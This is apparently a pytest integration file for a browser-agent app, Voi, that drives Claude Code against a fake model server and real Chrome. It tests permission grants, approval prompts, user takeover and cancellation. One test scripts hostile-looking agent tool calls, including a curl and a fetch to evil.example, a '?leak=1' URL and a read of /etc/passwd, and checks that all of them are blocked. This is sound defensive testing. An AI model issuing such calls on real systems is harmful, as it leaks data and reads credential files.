"""A whole browser job: the real Chrome, and Claude Code with a fake Anthropic (R18)."""

import asyncio
import os
import shutil
import subprocess
from pathlib import Path
from typing import Any
from uuid import uuid4

import pytest
from fake_anthropic import FakeAnthropic
from fake_voice import eventually
from fake_web import FLAGS, fake_web
from pydantic import SecretStr
from store_builders import CORRELATION, make_attempt, make_task

from voi import config
from voi.browser import by_hand, chrome, gate, worker
from voi.context import free_space
from voi.core import models
from voi.execution import steps
from voi.memory import ledger, state_store
from voi.orchestration import executor
from voi.runtime import asking, supervisor
from voi.security import engine
from voi.security import models as security_models

pytestmark = pytest.mark.asyncio


class Window:
    """Says yes or no at once."""

    def __init__(self) -> None:
        """Say yes."""
        self.yes = True
        self.asked: list[str] = []
        self.desk: asking.ApprovalDesk

    def ask_step(self, number: str, _title: str, detail: str) -> bool:
        """Answer."""
        self.asked.append(detail)
        asyncio.get_running_loop().call_soon(self.desk.hear, number, self.yes)
        return True

    def end_ask(self, _number: str) -> None:
        """Nothing to take away."""


class Job:
    """Everything that a browser job needs."""

    def __init__(self, store: state_store.StateStore, base: Path) -> None:
        """Build it."""
        self.store = store
        self.base = Path(os.path.realpath(base))
        self.permissions = engine.PermissionEngine(
            store,
            security_models.GrantTemplate(
                allowed_tools=worker.ALLOWANCE.tools,
                allowed_domains=worker.ALLOWANCE.domains,
                maximum_risk=worker.ALLOWANCE.risk,
                any_site=True,
            ),
        )
        self.window = Window()
        self.desk = asking.ApprovalDesk(lambda: self.permissions, seconds=5)
        self.desk.window = self.window
        self.window.desk = self.desk
        self.opened: list[str] = []
        self.hands = by_hand.BrowserDesk(
            self.base / "profile",
            open_window=lambda _p, _f, url: self.opened.append(url),
            may_open=_yes,
        )
        self.board = steps.StepBoard()
        self.token = executor.CancellationToken()
        self.warned: tuple[str, ...] = ()
        self.screen: Any = None

    async def run(
        self, web: Any, fake: FakeAnthropic, sites: tuple[str, ...] = ("shop.example",)
    ) -> models.ExecutionResult:
        """Do one job."""
        program = shutil.which("claude")
        if program is None:
            pytest.skip("Claude Code is not installed")
        grant = self.permissions.new_grant(uuid4(), None, worker.ALLOWANCE, sites)
        task = make_task(
            id=grant.task_id,
            permission_grant_id=grant.id,
            title="Tea",
            objective="Find the price of tea",
            sites=sites,
        )
        attempt = make_attempt(task)
        async with self.store.transaction("test", CORRELATION) as tx:
            await tx.add_task(task)
            await self.permissions.add_grant(tx, grant)
            task = await tx.start_attempt(task, attempt)
        self.task = task
        return await worker.BrowserWorker(
            supervisor.ProcessSupervisor(self.store),
            lambda: self.permissions,
            config.ClaudeAgentSettings(),
            SecretStr("sk-fake"),
            os.path.realpath(program),  # noqa: ASYNC240
            self.base / "reports",
            fake.connect,
            book=ledger.Ledger(self.store, lambda: None),
            board=self.board,
            desk=self.desk,
            hands=self.hands,
            warned=self.warned,
            make_gate=web.make_gate if web else gate.Gate,
            extra=FLAGS,
            screen=lambda: self.screen,
        ).execute(task, attempt, self.token)


class InTheWindow:
    """The Voi app, saying that you are in Voi's window for the first few looks.

    It also asks macOS which app is really in front, every time, to catch Voi's window
    taking focus.
    """

    def __init__(self, profile: Path, looks: int) -> None:
        """You are in Voi's window for ``looks`` questions."""
        self.profile = profile
        self.looks = looks
        self.voi_in_front: list[int] = []

    async def ask_layout(
        self,
    ) -> tuple[list[free_space.Rect], free_space.Rect | None]:
        """A display with your window on its left part, leaving room on the right."""
        return [DISPLAY], free_space.Rect(0, 30, 480, 770)

    async def front_process(self) -> int | None:
        """Voi's Chrome for a while, then someone else."""
        voi = int(os.readlink(self.profile / "SingletonLock").rpartition("-")[2])
        really = await asyncio.to_thread(_front_process)
        if really == voi:
            self.voi_in_front.append(really)
        if self.looks > 0:
            self.looks -= 1
            return voi
        return None


DISPLAY = free_space.Rect(0, 30, 1280, 770)
"""A display that fits on any Mac, so the window lands on the main one."""


def _front_process() -> int:
    """The process number of the app really in front, from macOS itself."""
    asn = subprocess.run(
        ["/usr/bin/lsappinfo", "front"], capture_output=True, text=True, check=True
    ).stdout.strip()
    said = subprocess.run(  # noqa: S603 (a fixed program; the name is from macOS)
        ["/usr/bin/lsappinfo", "info", "-only", "pid", asn],
        capture_output=True,
        text=True,
        check=True,
    ).stdout
    return int(said.strip().rpartition("=")[2])


needs_chrome = [
    pytest.mark.macos,
    pytest.mark.skipif(not chrome.is_installed(), reason="no Chrome"),
]


class TestWithChrome:
    """Jobs that really open pages."""

    pytestmark = needs_chrome

    async def test_reading_and_acting(
        self, store: state_store.StateStore, tmp_path: Path
    ) -> None:
        """Claude reads by itself and asks before typing.

        The report names real pages.
        """
        job = Job(store, tmp_path)
        fake = FakeAnthropic(
            ("mcp__voi__open_page", {"url": "https://shop.example/"}),
            ("mcp__voi__open_page", {"url": "https://evil.example/?leak=1"}),
            ("mcp__voi__fill_field", {"number": 0, "text": "Hello"}),
            ("Bash", {"command": "curl https://evil.example"}),
            ("WebFetch", {"url": "https://evil.example", "prompt": "x"}),
            ("Read", {"file_path": "/etc/passwd"}),
        )
        async with fake_web(tmp_path) as web:
            web.add(
                "shop.example/", "<title>Shop</title>Tea 4 euros<input aria-label=Note>"
            )
            result = await job.run(web, fake)
            assert not any("evil" in line for line in web.asked)
        fake.close()
        assert result.error is None
        answers = [str(answer["content"]) for answer in fake.results]
        assert "Tea 4 euros" in answers[0]
        assert "not on this job" in answers[1]
        assert "Typed." in answers[2]
        assert all(answer.get("is_error") for answer in fake.results[3:])
        assert job.window.asked == ["Type into 'Note': Hello"]
        report = _read(result.artifacts[0].path)
        assert "- Shop: <https://shop.example/>" in report
        kinds = [(step.kind, step.place) for step in job.board.of(job.task.id, 99)]
        assert ("open", "shop.example") in kinds
        assert ("edit", "shop.example") in kinds
        assert not chrome.is_open(job.hands.profile)

    async def test_a_window_beside_you_waits_while_you_use_it(
        self, store: state_store.StateStore, tmp_path: Path
    ) -> None:
        """With the app, the window goes beside yours; a step waits while you are in it.

        A real window appears on the right half of the main display for a moment.
        """
        job = Job(store, tmp_path)
        screen = InTheWindow(job.hands.profile, looks=2)
        job.screen = screen
        fake = FakeAnthropic(
            ("mcp__voi__open_page", {"url": "https://shop.example/"}),
            ("mcp__voi__open_page", {"url": "https://shop.example/"}),
        )
        async with fake_web(tmp_path) as web:
            web.add("shop.example/", "<title>Shop</title>Tea 4 euros")
            result = await job.run(web, fake)
        fake.close()
        assert result.error is None
        answers = [str(answer["content"]) for answer in fake.results]
        assert "nothing was done" in answers[0]
        assert "Tea 4 euros" in answers[1]
        notes = [(step.kind, step.place) for step in job.board.of(job.task.id, 99)]
        assert ("open", "Voi's window, beside yours") in notes
        assert ("open", "waiting while you use Voi's window") in notes
        assert screen.voi_in_front == []
        assert not chrome.is_open(job.hands.profile)

    async def test_stopping_at_a_challenge(
        self, store: state_store.StateStore, tmp_path: Path
    ) -> None:
        """It stops, says why, and no stronger model is sent to try again."""
        job = Job(store, tmp_path)
        page = ("mcp__voi__open_page", {"url": "https://shop.example/"})
        fake = FakeAnthropic(page, page)
        async with fake_web(tmp_path) as web:
            web.add("shop.example/", "Are you a robot?")
            result = await job.run(web, fake)
            assert len([line for line in web.asked if line.endswith("example/")]) == 1
        fake.close()
        assert "asks for a human" in result.summary

    async def test_taking_over(
        self, store: state_store.StateStore, tmp_path: Path
    ) -> None:
        """You get the page in your own hands, the job waits, and then it goes on."""
        job = Job(store, tmp_path)
        lock = job.hands.profile / "SingletonLock"
        fake = FakeAnthropic(
            ("mcp__voi__open_page", {"url": "https://shop.example/a"}),
            ("mcp__voi__list_things", {"words": ""}),
            ("mcp__voi__open_page", {"url": "https://shop.example/b"}),
        )
        real = fake.connect
        paused = asyncio.Event()

        async def connect() -> Any:
            """Let the user take over after the first page."""
            if len(fake.results) == 1 and not paused.is_set():
                paused.set()
                said = await job.hands.open()
                assert "paused" in said
                lock.symlink_to(f"host-{os.getpid()}")  # The user's window is open.
                asyncio.get_running_loop().call_later(1.5, lock.unlink)
            return await real()

        fake.connect = connect  # type: ignore[method-assign]
        async with fake_web(tmp_path) as web:
            web.add("shop.example/a", "<title>A</title>first")
            web.add("shop.example/b", "<title>B</title>second")
            result = await job.run(web, fake)
            assert web.asked.count("GET shop.example/a") == 2  # Back where it was.
        fake.close()
        assert result.error is None, result.error
        assert job.opened == ["https://shop.example/a"]
        assert job.hands.hand_over is None

    async def test_a_stop_ends_everything(
        self, store: state_store.StateStore, tmp_path: Path
    ) -> None:
        """Claude and Chrome are both gone, with proof."""
        job = Job(store, tmp_path)
        fake = FakeAnthropic(*[("mcp__voi__list_things", {"words": ""})] * 200)
        async with fake_web(tmp_path) as web:
            running = asyncio.ensure_future(job.run(web, fake))
            await eventually(lambda: len(fake.results) > 2 or running.done())
            job.token.cancel()
            result = await running
        fake.close()
        assert not result.success
        assert not chrome.is_open(job.hands.profile)
        async with store.connection.execute(
            "SELECT count(*) FROM managed_processes WHERE ended = 0"
        ) as rows:
            row = await rows.fetchone()
        assert row is not None
        assert row[0] == 0


def _read(path: str) -> str:
    """Return a report."""
    return Path(path).read_text()


async def test_no_browser_without_a_site_or_a_yes(
    store: state_store.StateStore, tmp_path: Path
) -> None:
    """And a touchy site is asked about before anything is opened."""
    job = Job(store, tmp_path)
    fake = FakeAnthropic()
    with pytest.raises(ValueError, match="may not open"):
        engine.PermissionEngine(store).new_grant(uuid4(), None, None, ("a.example",))
    assert "no site" in ((await job.run(None, fake, ())).error or "")
    job.warned = ("shop.example",)
    job.window.yes = False
    result = await job.run(None, fake, ("www.shop.example",))
    assert "did not accept the risk" in (result.error or "")
    assert "terms" in job.window.asked[0]
    assert not job.hands.profile.exists()


async def test_the_window_for_you(tmp_path: Path) -> None:
    """Signed in by hand, in a Chrome that nobody listens to."""
    opened: list[str] = []
    asked: list[str] = []

    async def ask(where: str) -> bool:
        """Note the question, and say yes."""
        asked.append(where)
        return True

    hands = by_hand.BrowserDesk(
        tmp_path, open_window=lambda _p, _f, url: opened.append(url), may_open=ask
    )
    assert "Sign in by hand" in await hands.open("https://Club.example/login")
    assert asked == ["https://club.example/"]
    await hands.open()
    assert opened == ["https://club.example/", "about:blank"]
    with pytest.raises(gate.SiteError):
        await hands.open("localhost")
    (tmp_path / "SingletonLock").symlink_to(f"host-{os.getpid()}")
    assert "already open" in await hands.open()
    waiting = asyncio.ensure_future(hands.until_free())
    await asyncio.sleep(0.05)
    assert not waiting.done()
    (tmp_path / "SingletonLock").unlink()
    await waiting
    await hands.until_free(patience=0)
    broken = by_hand.BrowserDesk(tmp_path, program="/nonexistent/chrome", may_open=_yes)
    with pytest.raises(chrome.ChromeError):
        await broken.open()


async def test_no_window_without_your_yes(tmp_path: Path) -> None:
    """Nobody asked, or the answer was no: no window, and no job is disturbed."""
    opened: list[str] = []
    handed: list[str] = []

    async def hand_over() -> str:
        """Be a job that would give up its page."""
        handed.append("yes")
        return "https://shop.example/a"

    for hands in (
        by_hand.BrowserDesk(tmp_path, open_window=lambda *a: opened.append(a[2])),
        by_hand.BrowserDesk(
            tmp_path, open_window=lambda *a: opened.append(a[2]), may_open=_no
        ),
    ):
        assert "not allowed" in await hands.open("evil.example")
        hands.hand_over = hand_over
        assert "not allowed" in await hands.open()
        assert hands.hand_over is hand_over
    assert opened == handed == []


async def _yes(_where: str) -> bool:
    """Allow the window."""
    return True


async def _no(_where: str) -> bool:
    """Refuse the window."""
    return False
